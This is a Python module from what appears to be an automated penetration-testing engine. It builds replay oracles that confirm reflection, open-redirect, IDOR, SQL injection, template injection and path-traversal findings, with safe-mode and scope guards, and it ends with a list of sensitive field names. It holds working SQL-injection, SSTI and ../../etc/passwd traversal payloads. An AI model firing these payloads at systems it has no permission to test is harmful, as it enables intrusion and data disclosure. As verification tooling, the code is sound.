"""Recipe-driven oracle builders (I3).

A finding can carry a ``verification_recipe`` — emitted by the probe that found
it — describing how to independently re-prove it. This module maps a recipe to
a concrete Oracle the Verifier runs. New bug classes plug in by registering a
builder here and having their probe emit the matching recipe; the verifier and
orchestrator stay generic. A recipe is required: a finding with no recipe cannot
be soundly verified (a title is an LLM assertion, not proof), so it stays a
candidate. There is deliberately no title-based fallback.

A recipe is a small dict: ``{"oracle": "<kind>", ...kind-specific fields}``.
"""

from __future__ import annotations

import asyncio
import contextlib
import hashlib
import hmac
import json
import logging
import re
import secrets
import time
from datetime import datetime, timezone
from typing import Any
from urllib.parse import parse_qsl, quote, unquote_plus, urlencode, urljoin, urlparse, urlsplit, urlunparse, urlunsplit

from engine.http_client import client_session, new_session

logger = logging.getLogger("zidonghua-shentou.oracles")


async def _acquire_with_retry(
    session: Any,
    base: str,
    *,
    attempts: int = 3,
    base_delay: float = 0.5,
    sleep: Any = None,
) -> dict | None:
    from engine.probes.auth import runner

    if sleep is None:
        sleep = asyncio.sleep
    for i in range(attempts):
        captured = await runner.acquire_test_auth(session, base)
        if captured:
            return captured
        if i < attempts - 1:
            await sleep(base_delay * 2**i)
    return None


def _is_safe_mode(intensity: str) -> bool:
    return (intensity or "normal").lower() == "safe"


async def _test_account(session: Any, base: str, intensity: str, *, retry: bool = False, **credentials: str) -> dict | None:
    """The one place an oracle gets a throwaway account.

    Signing up is a write on the target, so safe mode gets None and the oracle
    has to do without.
    """
    from engine.probes.auth import runner

    if _is_safe_mode(intensity):
        return None
    if retry:
        return await _acquire_with_retry(session, base)
    return await runner.acquire_test_auth(session, base, **credentials)


def _account_headers(session: Any, base: str, intensity: str):
    """Headers of one throwaway account, created on first use and then reused."""
    cached: dict[str, dict[str, str]] = {}

    async def headers() -> dict[str, str]:
        from engine.probes.auth.runner import auth_headers

        if "h" not in cached:
            captured = await _test_account(session, base, intensity)
            cached["h"] = auth_headers(captured) if captured else {}
        return cached["h"]

    return headers


def _anonymous_client(session: Any):
    """A client nobody is signed in on: no cookie jar and no cached answers, same
    pacing and scope."""
    import aiohttp

    parent_extras = getattr(session, "_ptai_extras", None)
    extras = {k: v for k, v in parent_extras.items() if k != "_response_cache"} if isinstance(parent_extras, dict) else None
    return client_session(cookie_jar=aiohttp.DummyCookieJar(), extras=extras)


async def _may_send(session: Any, url: str) -> bool:
    """For a request that goes past the primitives: False when it leaves the scope
    or the scan was stopped, else True once the rate allows it."""
    from engine.adaptive_pacing import ScanHalted
    from engine.probes.primitives import _out_of_scope, _pace_request, _session_extras

    extras = _session_extras(session)
    if _out_of_scope(extras, url):
        return False
    try:
        await _pace_request(extras, url)
    except ScanHalted:
        return False
    return True


def _gave_no_answer(status: int) -> bool:
    """True when a response says nothing about who may read the resource."""
    return status == 0 or status == 429 or status >= 500


def _with_param(url: str, param: str, value: str) -> str:
    """``url`` with the query parameter set to ``value``, other parameters kept."""
    parts = urlsplit(url)
    kept = [pair for pair in parts.query.split("&") if pair and unquote_plus(pair.split("=", 1)[0]) != param]
    query = "&".join([*kept, f"{param}={quote(value, safe='')}"])
    return urlunsplit(parts._replace(query=query, fragment=""))


def location_host(request_url: str, location: str) -> str:
    """The host a browser would open for this ``Location``, or "" if it has none.

    A canary that only sits in the path or query of a same-site redirect is not
    an off-site redirect. Browsers read a backslash as a slash and skip surplus
    slashes before the host, which urlsplit does not.
    """
    target = re.sub(r"[\t\r\n]", "", location or "").strip().replace("\\", "/")
    absolute = re.match(r"(https?):(/*)(.*)", target, re.I)
    if absolute and (len(absolute[2]) >= 2 or absolute[1].lower() != urlsplit(request_url).scheme):
        target = f"{absolute[1]}://{absolute[3]}"
    elif target.startswith("//"):
        target = "//" + target.lstrip("/")
    try:
        return (urlsplit(urljoin(request_url, target)).hostname or "").lower()
    except ValueError:
        return ""


# The reflection oracle injects this fresh. The raw '<' is the point: if it
# survives unescaped in the HTML body the input reflected unescaped (a server
# that escaped input renders '&lt;ptaiRX9173&gt;' and fails the check). This
# proves unescaped reflection, not that XSS executes. Benign, read-only — a fake
# tag name, not a script.
_REFLECT_TOKEN = "<ptaiRX9173>"
_COMMON_REFLECT_PARAMS = ("q", "search", "query", "s", "term", "name", "id")


def _reflection_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the reflection oracle, both branches.

    The proof is that the injected token's raw ``<`` survives UNESCAPED in the
    response. That establishes unescaped reflection ONLY, NOT that XSS executes
    (no script runs in the harness). The miss branch is framed as an abstain
    because the orchestrator never persists a refutation for a replay miss.
    """
    if passed:
        return (
            "reflection_unescaped: input reflected unescaped in HTML body "
            f"(token survived raw {successes}/{attempts}); proves unescaped "
            "reflection, not that XSS executes"
        )
    return f"reflection_unescaped: token did not survive unescaped ({successes}/{attempts}); abstain, not a refutation"


def _build_http_reflect_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Active reflection oracle. Injects a token whose raw ``<`` must survive
    unescaped in an HTML response, N/N times. ``recipe`` may hint ``param``;
    otherwise the param is discovered. The verdict comes from the token
    round-tripping unescaped, never from trusting the original finding. It proves
    unescaped reflection ONLY, not that XSS executes, which is why it carries the
    dedicated OracleKind.unescaped_reflection (not the generic replay kind) so no
    downstream consumer can re-narrate it as "XSS verified".
    """
    from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

    from engine.probes.primitives import http_get
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    target = (finding.get("target") or "").strip()
    if not target.startswith("http"):
        return None
    parts = urlsplit(target)
    params = parse_qsl(parts.query, keep_blank_values=True)
    hint = (recipe or {}).get("param")
    if hint:
        param_names = [hint]
    elif params:
        param_names = [params[0][0]]
    else:
        param_names = list(_COMMON_REFLECT_PARAMS)
    probe_urls = [urlunsplit(parts._replace(query=urlencode([(name, _REFLECT_TOKEN)] + [p for p in params if p[0] != name]))) for name in param_names]

    async def attempt() -> bool:
        for url in probe_urls:
            status, headers, body = await http_get(session, url)
            ctype = ""
            for key, value in (headers or {}).items():
                if key.lower() == "content-type":
                    ctype = value.lower()
            is_html = (not ctype) or ("html" in ctype)
            if status == 200 and is_html and _REFLECT_TOKEN in body:
                return True
        return False

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.unescaped_reflection,
        diff_builder=_reflection_diff,
    )


def redirect_canary_host() -> str:
    """Open-redirect proof host. Path ``/{iid}/`` is the per-install mark."""
    from engine.http_identity import redirect_canary_host as _host

    return _host()


def redirect_canary_mark() -> str:
    """Open-redirect probe URL unique to this install (Free SSL on the apex host)."""
    from engine.http_identity import redirect_canary_mark as _mark

    return _mark()


def __getattr__(name: str) -> str:
    # Tests still `from engine.oracles import _REDIRECT_CANARY`.
    if name == "_REDIRECT_CANARY":
        return redirect_canary_mark()
    raise AttributeError(f"module {__name__!r} has no attribute {name!r}")


def _build_open_redirect_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Open-redirect oracle. Re-injects our canary host into the redirect
    parameter and requires a 3xx whose Location leads to the canary host, N/N.
    The proof is where the Location goes, not the original finding.
    """
    from engine.probes.primitives import http_get
    from engine.verifier import IdempotentReplayOracle

    target = (finding.get("target") or "").strip()
    if not target.startswith("http"):
        return None
    parts = urlsplit(target)
    params = parse_qsl(parts.query, keep_blank_values=True)
    hint = (recipe or {}).get("param")
    param = hint or (params[0][0] if params else None)
    if not param:
        return None
    canary = f"http://{redirect_canary_mark()}/"
    canary_host = redirect_canary_host().lower()
    new_params = [(param, canary)] + [p for p in params if p[0] != param]
    probe_url = urlunsplit(parts._replace(query=urlencode(new_params)))

    async def attempt() -> bool:
        status, headers, _ = await http_get(session, probe_url)
        if status not in (301, 302, 303, 307, 308):
            return False
        location = ""
        for key, value in (headers or {}).items():
            if key.lower() == "location":
                location = value
        return location_host(probe_url, location) == canary_host

    return IdempotentReplayOracle.for_intensity(attempt, intensity)


_MEMBERS_MAY_BE_MEANT_TO = (
    "whether the app means its members to see this is not something a request can show, "
    "so rule out a member directory or shared content before reporting broken access control"
)
_PUBLIC_RECORD_DIFF = (
    "differential: a request with no account reads the same record, so it is public "
    "and nobody's access is broken; abstain, not a refutation"
)
_UNKNOWN_ACCESS_DIFF = (
    "differential: both accounts read the record, but the target gave no usable answer to "
    "the same request without an account, so it may be public; abstain, not a refutation"
)


def _classify_abstain_reason(*, bootstrap_failed: bool, unreachable: bool) -> str:
    """Honest abstain wording for the differential oracle.

    Distinguishes "verification could not run" (target unavailable) from "the
    oracle ran and access was not granted" so a scan reviewer never reads a
    transient target failure as a confident non-finding. Pure: no I/O.
    """
    if bootstrap_failed:
        return (
            "differential: verification could not run because two test accounts "
            "could not be created (target unavailable or rate-limited); abstain, "
            "not a non-finding"
        )
    # Precedence: unreachable wins on mixed signals. If any read hit the transport
    # sentinel, prefer "verification prevented" over the read-negative wording so a
    # transient failure is never reported as a confident non-finding.
    if unreachable:
        return (
            "differential: target was unreachable during verify (a victim read "
            "returned no response); verification prevented by target "
            "unavailability, abstain, not a non-finding"
        )
    return "differential: the test accounts did not both read the victim's record (access was not granted); abstain, not a refutation"


_MISSING = object()


def _dig(data: Any, field: str):
    """Find ``field`` at the top level or one level deep (e.g. {"user": {...}})."""
    if isinstance(data, dict):
        if field in data:
            return data[field]
        for value in data.values():
            if isinstance(value, dict) and field in value:
                return value[field]
    return None


class _DifferentialReadOracle:
    """IDOR/BOLA oracle by cross-principal differential.

    Bootstraps TWO independent, unrelated accounts (each in its own session +
    cookie jar, so cookie identities never bleed together) and proves both can
    read the victim's full record (``id_field == expect_id``), N/N. Two newly
    created accounts cannot both own the victim's object, so if both read it the
    endpoint ignores ownership, no need to know either account's own id. A record
    that a request with no account can read too is public, which makes the oracle
    abstain. No session or secret is persisted: the recipe carries only the
    victim URL + expected id.
    """

    def __init__(
        self,
        base: str,
        victim_url: str,
        id_field: str,
        expect_id: str,
        n: int,
        extras: dict[str, Any] | None = None,
        intensity: str = "normal",
    ):
        from engine.receipt import OracleKind

        self.kind = OracleKind.differential
        self._base = base
        self._victim_url = victim_url
        self._id_field = id_field
        self._expect_id = str(expect_id)
        self._n = max(1, n)
        # Opt-in safety context copied off the verifier session so the throwaway
        # accounts this oracle bootstraps honor strict_scope + rate limits (P1-B).
        self._extras = extras if isinstance(extras, dict) else None
        self._intensity = (intensity or "normal").lower()

    async def _anonymous_read(self) -> str:
        """"public", "private", or "unknown" when the target gave no usable answer."""
        from engine.probes.primitives import http_get

        anonymous = new_session(extras=self._extras)
        try:
            status, _, body = await http_get(anonymous, self._victim_url)
        finally:
            await anonymous.close()
        if _gave_no_answer(status):
            return "unknown"
        return "public" if status == 200 and self._is_victim_record(body) else "private"

    def _is_victim_record(self, body: str) -> bool:
        try:
            data = json.loads(body)
        except (ValueError, TypeError):
            return False
        return str(_dig(data, self._id_field)) == self._expect_id

    async def _reads_victim(self, session: Any, headers: dict[str, str]) -> tuple[bool, bool]:
        """Return (read_ok, unreachable). ``unreachable`` is True only on the
        http_get transport sentinel (status 0), distinguishing a target that did
        not respond from a genuine 403/200-wrong-id denial."""
        from engine.probes.primitives import http_get

        status, _, body = await http_get(session, self._victim_url, headers=headers)
        if status == 0:
            return False, True
        return status == 200 and self._is_victim_record(body), False

    async def verify(self):

        from engine.probes.auth.runner import auth_headers
        from engine.receipt import Evidence
        from engine.verifier import OracleResult

        # Safe mode forbids mutating the target. Bootstrapping two throwaway
        # accounts is a write (signup), so under intensity="safe" we abstain and
        # let the finding stay an honest candidate rather than earn a verdict by
        # creating data (P1-C). The probe sweep skips destructive-low probes for
        # the same reason.
        if self._intensity == "safe":
            return OracleResult(
                passed=False,
                evidence=Evidence(diff="skipped: safe mode forbids creating test accounts to verify"),
                successes=0,
                attempts=self._n,
            )

        # Before any account is made: a public record needs none to be ruled out.
        anonymous = await self._anonymous_read()
        if anonymous == "public":
            return OracleResult(passed=False, evidence=Evidence(diff=_PUBLIC_RECORD_DIFF), successes=0, attempts=self._n)

        sessions: list[Any] = []
        try:
            accounts: list[tuple[Any, dict[str, str]]] = []
            for _ in range(2):
                # Carry the engagement's scope / rate-limit guard onto each
                # throwaway session so signup and reads can't wander off-host (P1-B),
                # and share the one rps budget rather than opening a new one.
                s = new_session(extras=self._extras)
                sessions.append(s)
                captured = await _test_account(s, self._base, self._intensity, retry=True)
                if not captured:
                    return OracleResult(
                        passed=False,
                        evidence=Evidence(diff=_classify_abstain_reason(bootstrap_failed=True, unreachable=False)),
                        successes=0,
                        attempts=self._n,
                    )
                accounts.append((s, auth_headers(captured)))

            successes = 0
            # unreachable is OR-accumulated across all reads and takes precedence
            # over a same-run read-negative when classifying the abstain reason.
            unreachable = False
            for _ in range(self._n):
                both_read = True
                for s, h in accounts:
                    read_ok, was_unreachable = await self._reads_victim(s, h)
                    if was_unreachable:
                        unreachable = True
                    if not read_ok:
                        both_read = False
                        break
                if both_read:
                    successes += 1
            if successes == self._n and anonymous == "unknown":
                return OracleResult(passed=False, evidence=Evidence(diff=_UNKNOWN_ACCESS_DIFF), successes=0, attempts=self._n)
            if successes == self._n:
                return OracleResult(
                    passed=True,
                    evidence=Evidence(
                        diff=(
                            f"two unrelated accounts, both created for this check, read the record with {self._id_field}={self._expect_id} at "
                            f"{self._victim_url}, which a request with no account could not; {_MEMBERS_MAY_BE_MEANT_TO}"
                        )
                    ),
                    successes=successes,
                    attempts=self._n,
                )
            return OracleResult(
                passed=False,
                evidence=Evidence(diff=_classify_abstain_reason(bootstrap_failed=False, unreachable=unreachable)),
                successes=successes,
                attempts=self._n,
            )
        finally:
            for s in sessions:
                await s.close()


def _build_differential_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    from engine.verifier import REPLAY_N_BY_INTENSITY

    victim_url = ((recipe or {}).get("victim_url") or finding.get("target") or "").strip()
    expect_id = (recipe or {}).get("expect_id")
    id_field = (recipe or {}).get("id_field", "id")
    if not victim_url.startswith("http") or expect_id is None:
        return None
    parts = urlsplit(victim_url)
    base = urlunsplit((parts.scheme, parts.netloc, "", "", ""))
    n = REPLAY_N_BY_INTENSITY.get(intensity, 3)
    # Carry the verifier session's opt-in safety context (strict_scope /
    # rate limits) onto the throwaway accounts this oracle bootstraps, and pass
    # the intensity so it can abstain from creating accounts under safe mode.
    extras = getattr(session, "_ptai_extras", None)
    return _DifferentialReadOracle(
        base,
        victim_url,
        id_field,
        expect_id,
        n,
        extras=extras if isinstance(extras, dict) else None,
        intensity=intensity,
    )


def _build_error_signature_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Forced-error disclosure oracle. Re-sends the same malformed JSON the probe
    used and confirms the framework / stack-trace / debugger marker comes back,
    N/N. The proof is the marker reappearing on replay, never the original
    finding. Read-only: malformed input trips an error path, it does not mutate
    state, so replaying it is safe in every mode. Routes through http_post_json
    so strict_scope and rate limits are honored.
    """
    from engine.probes.primitives import http_post_json
    from engine.probes.web.forced_error import without_request_path
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    marker = (recipe or {}).get("marker")
    payload = (recipe or {}).get("payload")
    if not url.startswith("http") or not marker or payload is None:
        return None

    async def attempt() -> bool:
        _, _, body = await http_post_json(session, url, payload)
        return marker in without_request_path(body or "", url)

    return IdempotentReplayOracle.for_intensity(attempt, intensity)


def _build_mcp_exposure_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """MCP-exposure oracle. Asks for the tool list again, as any MCP client does,
    and confirms a valid tool inventory comes back, N/N. The proof is the protocol
    response (jsonrpc 2.0 + result.tools list), not the original finding.
    Read-only (a discovery call), so it is safe in every mode; routes through
    http_post_json so strict_scope and rate limits are honored.
    """
    from engine.probes.web.ai_recon import list_mcp_tools
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    if not url.startswith("http"):
        return None

    async def attempt() -> bool:
        # The finding says "unauthenticated", so no cookie an earlier oracle's account left behind.
        async with _anonymous_client(session) as clean:
            return await list_mcp_tools(clean, url) is not None

    return IdempotentReplayOracle.for_intensity(attempt, intensity)


class _SqliBooleanBlindOracle:
    """Boolean-blind SQLi oracle for a query parameter.

    Injects a TRUE condition (``OR '1'='1'``) and its FALSE twin (``OR '1'='2'``)
    into the parameter and confirms the TRUE response returns data the FALSE one
    does not, N/N. The pair differs only in the boolean, so a stable difference is
    proof the input is evaluated as SQL (a non-injectable endpoint returns the
    same empty result for both, so the oracle abstains). Read-only GETs. If the
    endpoint needs auth it bootstraps a throwaway session, skipped under safe mode
    (signup is a write) exactly like the differential oracle.

    A page whose length changes by itself (rotating recommendations, timings) is
    longer for TRUE about half the time, so one pair proves little. Every TRUE
    page has to be longer than every FALSE page, by more than pages of the same
    kind differ among themselves. The order alternates and each pair uses new
    literals, so neither warm-up nor a page chosen by its URL looks like SQL.
    """

    # The common string-quote contexts. {b} equals {a} for TRUE and not for FALSE.
    _CONTEXTS = (
        "ptaiZ%' OR '{a}'='{b}' -- ",  # LIKE '%...%'
        "ptaiZ' OR '{a}'='{b}' -- ",  # = '...'
        "ptaiZ') OR ('{a}'='{b}' -- ",  # ('...')
    )
    _MIN_PAIRS = 6

    def __init__(self, url_template: str, base: str, extras, intensity: str):
        from engine.receipt import OracleKind
        from engine.verifier import REPLAY_N_BY_INTENSITY

        self.kind = OracleKind.idempotent_replay
        self._url_template = url_template
        self._base = base
        self._extras = extras if isinstance(extras, dict) else None
        self._intensity = (intensity or "normal").lower()
        self._n = max(self._MIN_PAIRS, REPLAY_N_BY_INTENSITY.get(intensity, 3))

    async def _fetch(self, session, headers, inject):
        from engine.probes.primitives import http_get

        url = self._url_template.replace("{payload}", quote(inject, safe=""))
        status, _, body = await http_get(session, url, headers=headers or None)
        return status, (body or "")

    async def _separated_pairs(self, session, headers, context: str) -> int:
        """How many TRUE/FALSE pairs in a row kept TRUE pages apart from FALSE ones."""
        true_sizes: list[int] = []
        false_sizes: list[int] = []
        for i in range(self._n):
            a, other = str(i + 1), str(i + 2)
            pair = [(true_sizes, a), (false_sizes, other)]
            for sizes, b in pair if i % 2 == 0 else reversed(pair):
                status, body = await self._fetch(session, headers, context.format(a=a, b=b))
                if status != 200:
                    return i
                sizes.append(len(body))
            own_variation = max(max(true_sizes) - min(true_sizes), max(false_sizes) - min(false_sizes))
            if min(true_sizes) - max(false_sizes) <= 2 * own_variation:
                return i
        return self._n

    async def verify(self):

        from engine.probes.auth.runner import auth_headers
        from engine.receipt import Evidence
        from engine.verifier import OracleResult

        session = new_session(extras=self._extras)
        try:
            headers: dict[str, str] = {}
            # The injectable endpoint may sit behind auth; bootstrap a throwaway
            # session unless safe mode forbids the signup write.
            captured = await _test_account(session, self._base, self._intensity, retry=True)
            if captured:
                headers = auth_headers(captured)
            for context in self._CONTEXTS:
                successes = await self._separated_pairs(session, headers, context)
                if successes == self._n:
                    return OracleResult(
                        passed=True,
                        evidence=Evidence(diff="TRUE (OR 1=1) returned rows the FALSE (OR 1=2) twin did not"),
                        successes=successes,
                        attempts=self._n,
                    )
            return OracleResult(
                passed=False,
                evidence=Evidence(diff="no boolean-blind context produced a stable difference"),
                successes=0,
                attempts=self._n,
            )
        finally:
            await session.close()


def _build_sqli_boolean_blind_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    url_template = ((recipe or {}).get("url_template") or "").strip()
    if "{payload}" not in url_template:
        return None
    parts = urlsplit(url_template.replace("{payload}", ""))
    base = urlunsplit((parts.scheme, parts.netloc, "", "", ""))
    if not base.startswith("http"):
        return None
    extras = getattr(session, "_ptai_extras", None)
    return _SqliBooleanBlindOracle(url_template, base, extras if isinstance(extras, dict) else None, intensity)


def _with_strong_product(payload: str, marker: str) -> tuple[str, str] | None:
    """``payload`` and ``marker``, or None when the marker proves nothing.

    Recipes stored by older versions multiply 7*7 and look for "49", which any
    price, date or token can contain. They get a product no page shows by chance.
    """
    if len(marker) >= 5:
        return payload, marker
    strong, swapped = re.subn(r"\b7\s*\*\s*7\b", "41231*48271", payload)
    return (strong, str(41231 * 48271)) if swapped and marker == "49" else None


def _shows_product(body: str | None, marker: str) -> bool:
    """Whether the page holds the product, which FreeMarker prints as 13,289 by default."""
    grouped = f"{int(marker):,}" if marker.isdecimal() else marker
    return marker in (body or "") or grouped in (body or "")


def _ssti_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the SSTI oracle, both branches.

    The proof is that the eval marker rendered for the polyglot payload and was
    absent for the benign control twin. That establishes the marker rendered ONLY
    for the template payload (the input was evaluated as a template, not echoed),
    which is slightly weaker than asserting a specific eval result: the control is
    a different-shaped inert string, not a structural value-twin of the polyglot.
    """
    if passed:
        return (
            "ssti_template_eval: eval marker rendered for the polyglot but absent "
            f"for the benign control twin ({successes}/{attempts}); proves the "
            "marker rendered only for the template payload"
        )
    return (
        f"ssti_template_eval: marker did not render for the polyglot while staying absent for the control ({successes}/{attempts}); abstain, not a refutation"
    )


def _build_ssti_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Server-side template injection oracle (false-control twin).

    Re-sends the polyglot payload and a benign control twin into the same
    parameter, and confirms the eval marker appears ONLY for the polyglot. The
    polyglot is template-evaluated (e.g. ``${{137*97}}`` -> ``13289``) while the
    control is an inert string the page can only echo verbatim, so a stable
    asymmetry is proof the input is evaluated as a template. A page that echoes
    the marker regardless renders it for the control too, so the twin makes the
    oracle abstain rather than earn a false verdict. Read-only GETs.

    The control is a fixed inert literal, not a per-run random nonce: the verdict
    is N/N idempotent replay, so the control string must stay stable across every
    replay attempt. Its only job is to be a non-template token the page can echo
    but never evaluate.
    """
    from engine.probes.primitives import http_get
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    param = (recipe or {}).get("param", "q")
    polyglot = (recipe or {}).get("polyglot")
    marker = (recipe or {}).get("marker")
    if not url.startswith("http") or not polyglot or not marker:
        return None
    strong = _with_strong_product(str(polyglot), str(marker))
    if strong is None:
        return None
    polyglot, marker = strong
    control = "ptaictlZ9173"

    async def attempt() -> bool:
        pstatus, _, pbody = await http_get(session, _with_param(url, param, polyglot))
        cstatus, _, cbody = await http_get(session, _with_param(url, param, control))
        # The proof is the marker differential, NOT a 200: error-based SSTI
        # (PortSwigger's #1 web technique of 2025) renders the marker on a 4xx/5xx
        # error page. Require only a real response (http_get returns status 0 on a
        # transport error); the benign control twin remains the false-positive guard.
        return pstatus != 0 and cstatus != 0 and _shows_product(pbody, marker) and not _shows_product(cbody, marker)

    return IdempotentReplayOracle.for_intensity(attempt, intensity, diff_builder=_ssti_diff)


def _stored_ssti_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the stored-SSTI oracle, both branches.

    The proof is evaluation, not reflection: the multiplication marker appeared on
    read-back for the stored template payload and was absent for the inert control
    twin. A page that only echoes input renders the payload verbatim so the marker
    never appears, and a page carrying the marker statically renders it for the
    control too, which makes the oracle abstain rather than earn a false verdict.
    """
    if passed:
        return (
            "stored_ssti: the stored template payload evaluated on read-back "
            f"({successes}/{attempts}); the marker rendered for the payload and was "
            "absent for the inert control twin (server-side template injection)"
        )
    return (
        "stored_ssti: the marker did not render for the stored payload, or the "
        f"control twin produced it too ({successes}/{attempts}); abstain, not a "
        "refutation"
    )


# Inert control twin for the stored-SSTI oracle. Deliberately NOT template syntax:
# an evaluating server can only echo it, so a marker that appears for the control
# proves the page carries it statically instead of evaluating stored input.
_STORED_SSTI_CONTROL = "ptaictlZ9173"


def _build_stored_ssti_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Stored-SSTI oracle (POST-then-GET round-trip, inert-control twin).

    POSTs a template payload ("{{137*97}}") to ``store_url[store_param]`` and GETs
    ``read_url``, PASSing iff the evaluated marker ("13289") appears on read-back,
    N/N. Evaluation is the proof: a page that merely echoes input renders the
    payload verbatim, so the marker never appears. The inert control runs FIRST and
    must not produce the marker, which rules out a page carrying it statically. A
    page that keeps every entry already shows the marker from an earlier payload, so
    each attempt then asks for a product nobody has stored before.
    Reuses OracleKind.server_state (a stored, read-back effect), mirroring the
    stored-XSS oracle's form-then-JSON POST shapes.
    """
    from engine.probes.primitives import http_get, http_post_form, http_post_json
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    store_url = ((recipe or {}).get("store_url") or "").strip()
    read_url = ((recipe or {}).get("read_url") or "").strip()
    store_param = (recipe or {}).get("store_param", "bio")
    payload = (recipe or {}).get("payload") or "{{137*97}}"
    marker = (recipe or {}).get("marker") or "13289"
    if not store_url.startswith("http") or not read_url.startswith("http"):
        return None
    _base = f"{urlsplit(store_url).scheme}://{urlsplit(store_url).netloc}"
    # Profile sinks are behind a session: one signup sets the cookie and returns
    # a bearer header.
    _headers = _account_headers(session, _base, intensity)

    async def _renders_marker(value: str, headers: dict[str, str], marker: str = marker) -> bool:
        # Read back after EACH body shape, not on POST status: a server that reads
        # form fields returns 200 to a JSON POST while storing nothing, so trusting
        # the status would stop early with the value never planted.
        for poster in (http_post_form, http_post_json):
            _, _, pbody = await poster(
                session,
                store_url,
                {store_param: value},
                headers=headers,
            )
            # Flask-style POST-redirect-GET renders the stored value in the POST
            # response itself (the client follows the 302), and that store URL is
            # usually POST-only, so a separate GET returns 405. Checking the POST
            # body first keeps those sinks provable instead of abstaining.
            if _shows_product(pbody, marker):
                return True
            rstatus, _, rbody = await http_get(session, read_url, headers=headers)
            if rstatus == 200 and _shows_product(rbody, marker):
                return True
        return False

    async def attempt() -> bool:
        headers = await _headers()
        # Control first: a marker that survives an inert string is static page
        # content, so the payload's marker would prove nothing.
        if not await _renders_marker(_STORED_SSTI_CONTROL, headers):
            return await _renders_marker(payload, headers)
        a, b = 10007 + secrets.randbelow(80000), 10007 + secrets.randbelow(80000)
        fresh_payload, swapped = re.subn(r"\d+\s*\*\s*\d+", f"{a}*{b}", payload, count=1)
        if not swapped or await _renders_marker(_STORED_SSTI_CONTROL, headers, str(a * b)):
            return False
        return await _renders_marker(fresh_payload, headers, str(a * b))

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.server_state,
        diff_builder=_stored_ssti_diff,
    )


def _path_traversal_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the path-traversal oracle, both branches.

    The proof is that the file-content marker surfaced for the traversal payload
    and was absent for the benign control twin. That establishes the marker
    appeared ONLY for the traversal payload (the host file was disclosed, not
    coincidentally present on every page), so a page that always contains the
    marker fails the twin and the oracle abstains.
    """
    if passed:
        return (
            "path_traversal_disclosure: file-content marker surfaced for the "
            f"traversal payload but absent for the benign control twin ({successes}/"
            f"{attempts}); proves the host file was disclosed, not coincidentally present"
        )
    return (
        "path_traversal_disclosure: marker did not surface for the traversal payload "
        f"while staying absent for the control ({successes}/{attempts}); abstain, not a refutation"
    )


def _build_path_traversal_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Path-traversal / LFI oracle (false-control twin).

    Re-sends the traversal payload and a benign control twin through the same
    parameter, and confirms the file-content marker appears ONLY for the traversal
    payload. The traversal payload climbs out of the base dir and discloses a host
    file (e.g. ``../../etc/passwd`` -> ``root:x:0:0:``) while the control is an
    inert filename the page can only fail to find, so a stable asymmetry is proof
    the parameter reaches the filesystem. A page that contains the marker
    regardless surfaces it for the control too, so the twin makes the oracle
    abstain rather than earn a false verdict. Read-only GETs.

    The control is a fixed inert literal, not a per-run random nonce: the verdict
    is N/N idempotent replay, so the control string must stay stable across every
    replay attempt. Its only job is to be a non-traversal token the page can never
    resolve to the disclosed file.
    """
    from engine.probes.primitives import http_get
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    param = (recipe or {}).get("param", "name")
    payload = (recipe or {}).get("payload")
    marker = (recipe or {}).get("marker")
    if not url.startswith("http") or not payload or not marker:
        return None
    control = "ptaictlZ9173"

    async def attempt() -> bool:
        pstatus, _, pbody = await http_get(session, _with_param(url, param, payload))
        cstatus, _, cbody = await http_get(session, _with_param(url, param, control))
        # The proof is the marker differential, NOT a 200: require only a real
        # response (http_get returns status 0 on a transport error). The benign
        # control twin remains the false-positive guard.
        return pstatus != 0 and cstatus != 0 and (marker in (pbody or "")) and (marker not in (cbody or ""))

    return IdempotentReplayOracle.for_intensity(attempt, intensity, diff_builder=_path_traversal_diff)


# Secret/PII field names that no legitimately public API returns unauthenticated.
# "email" is deliberately excluded: public APIs expose it routinely, so it is not
# proof of a leak on its own.
_SENSITIVE_KEYS = frozenset(
    (
        "password",
        "passwordhash",
        "passwd",
        "creditcard",
        "credit_card",
        "cardnumber",
        "card_number",
        "cvv",
        "ssn",
        "apikey",
        "api_key",
        "secret",
        "clientsecret",
        "totpsecret",
        "privatekey",
        "private_key",
        "token",
        "accesstoken",
        "access_token",
        "refreshtoken",
        "refresh_token",
        "sessiontoken",
        "session_token",
    )
)


# A bare token is often public by design (anti-CSRF, guest session), so it only
# counts next to the identity it belongs to.
_TOKEN_KEYS = frozenset(k for k in _SENSITIVE_KEYS if k.endswith("token"))
# These hold numbers, so digits are what makes a value real.
_CARD_KEYS = {"creditcard": 12, "credit_card": 12, "cardnumber": 12, "card_number": 12, "cvv": 3, "ssn": 9}
_IDENTITY_KEYS = frozenset(("username", "user_name", "user_id", "userid", "login"))
_EMAIL_VALUE = re.compile(r"[^@\s]+@[^@\s]+\.[^@\s]+")
# Masks and form rules ("required|min:8").
